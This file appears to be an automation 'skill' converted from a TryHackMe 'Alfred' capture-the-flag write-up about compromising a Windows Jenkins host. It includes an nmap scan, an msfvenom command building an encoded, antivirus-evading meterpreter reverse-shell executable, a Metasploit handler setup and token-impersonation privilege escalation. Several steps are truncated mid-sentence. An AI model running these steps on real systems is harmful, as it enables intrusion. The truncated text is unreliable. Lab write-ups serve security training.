---
id: challenge-alfred-9f40ef
name: Alfred
description: In this room, we'll learn how to exploit a common misconfiguration on a widely used automation server(Jenkins - This tool is used to create continuous integration/continuous development pipelines that allow developers to automatically deploy their code once they made change to it). After which, we'll use an interesting privilege escalation method to get full system access. Since this is a Windows application, we'll be using Nishang to gain initial access. The repository contains a useful set of scripts for initial access, enumeration and privilege escalation. In this case, we'll be using the r
category: web
triggers: [alfred, general, unknown]
tools: [nmap, wget, netcat, python, file, radare2]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-9d0981a4a37f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Alfred

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-9d0981a4a37f.json` (`TECH-388DB782546831D3`)
**Source validation:** `imported`

## When to use

- Alfred
- general
- Unknown

## Steps

### 1. Initial Access

In this room, we'll learn how to exploit a common misconfiguration on a widely used automation server(Jenkins - This tool is used to create continuous integration/continuous development pipelines that allow developers to automatically deploy their code once they made change to it). After which, we'll use an interesting privilege escalation method to get full system access. Since this is a Windows application, we'll be using Nishang to gain initial access. The repository contains a useful set of

**Expected:** ┌──(kali㉿kali)-[~] └─$ sudo nmap -sC -sV -T4 -A -Pn -sS -n -O {target_ip} [sudo] password for kali: Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-27 11:47 EDT Nmap scan report for {target_ip} Host is up (0.20s latency). Not shown: 997 filtered tcp ports (no-response) PORT STATE SERVICE VERSION 80/tcp open http Microsoft IIS httpd 7.5 | http-methods: |_ Potentially risky methods: TRACE |_http-title: Site doesn't have a title (text/html). |_http-server-header: Microsoft-IIS/7.5 3389/tcp open 

### 2. Switching Shells

To make the privilege escalation easier, let's switch to a meterpreter shell using the following process. Use msfvenom to create the a windows meterpreter reverse shell using the following payload msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST=[IP] LPORT=[PORT] -f exe -o [SHELL NAME].exe This payload generates an encoded x86-64 reverse tcp meterpreter payload. Payloads are usually encoded to ensure that they are transmitted correctly, and also to evade anti

**Expected:** ┌──(kali㉿kali)-[~/alfred] └─$ msfvenom -p windows/meterpreter/reverse_tcp -a x86 --encoder x86/shikata_ga_nai LHOST={target_ip} LPORT=1234 -f exe -o nishang.exe [-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload Found 1 compatible encoders Attempting to encode payload with 1 iterations of x86/shikata_ga_nai x86/shikata_ga_nai succeeded with size 381 (iteration=0) x86/shikata_ga_nai chosen with final size 381 Payload size: 381 bytes Final size of exe file: 7380

### 3. Privilege Escalation

Now that we have initial access, let's use token impersonation to gain system access. Windows uses tokens to ensure that accounts have the right privileges to carry out particular actions. Account tokens are assigned to an account when users log in or are authenticated. This is usually done by LSASS.exe(think of this as an authentication process). This access token consists of: user SIDs(security identifier) group SIDs privileges amongst other things. More detailed information can be found here.

**Expected:** ┌──(kali㉿kali)-[~/alfred] └─$ msfconsole -q msf6 > use exploit/multi/handler [*] Using configured payload generic/shell_reverse_tcp msf6 exploit(multi/handler) > set PAYLOAD windows/meterpreter/reverse_tcp PAYLOAD => windows/meterpreter/reverse_tcp msf6 exploit(multi/handler) > set LHOST {target_ip} LHOST => {target_ip} msf6 exploit(multi/handler) > set LPORT 1234 LPORT => 1234 msf6 exploit(multi/handler) > run [*] Started reverse TCP handler on {target_ip}:1234 [*] Sending stage (175686 bytes) 

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
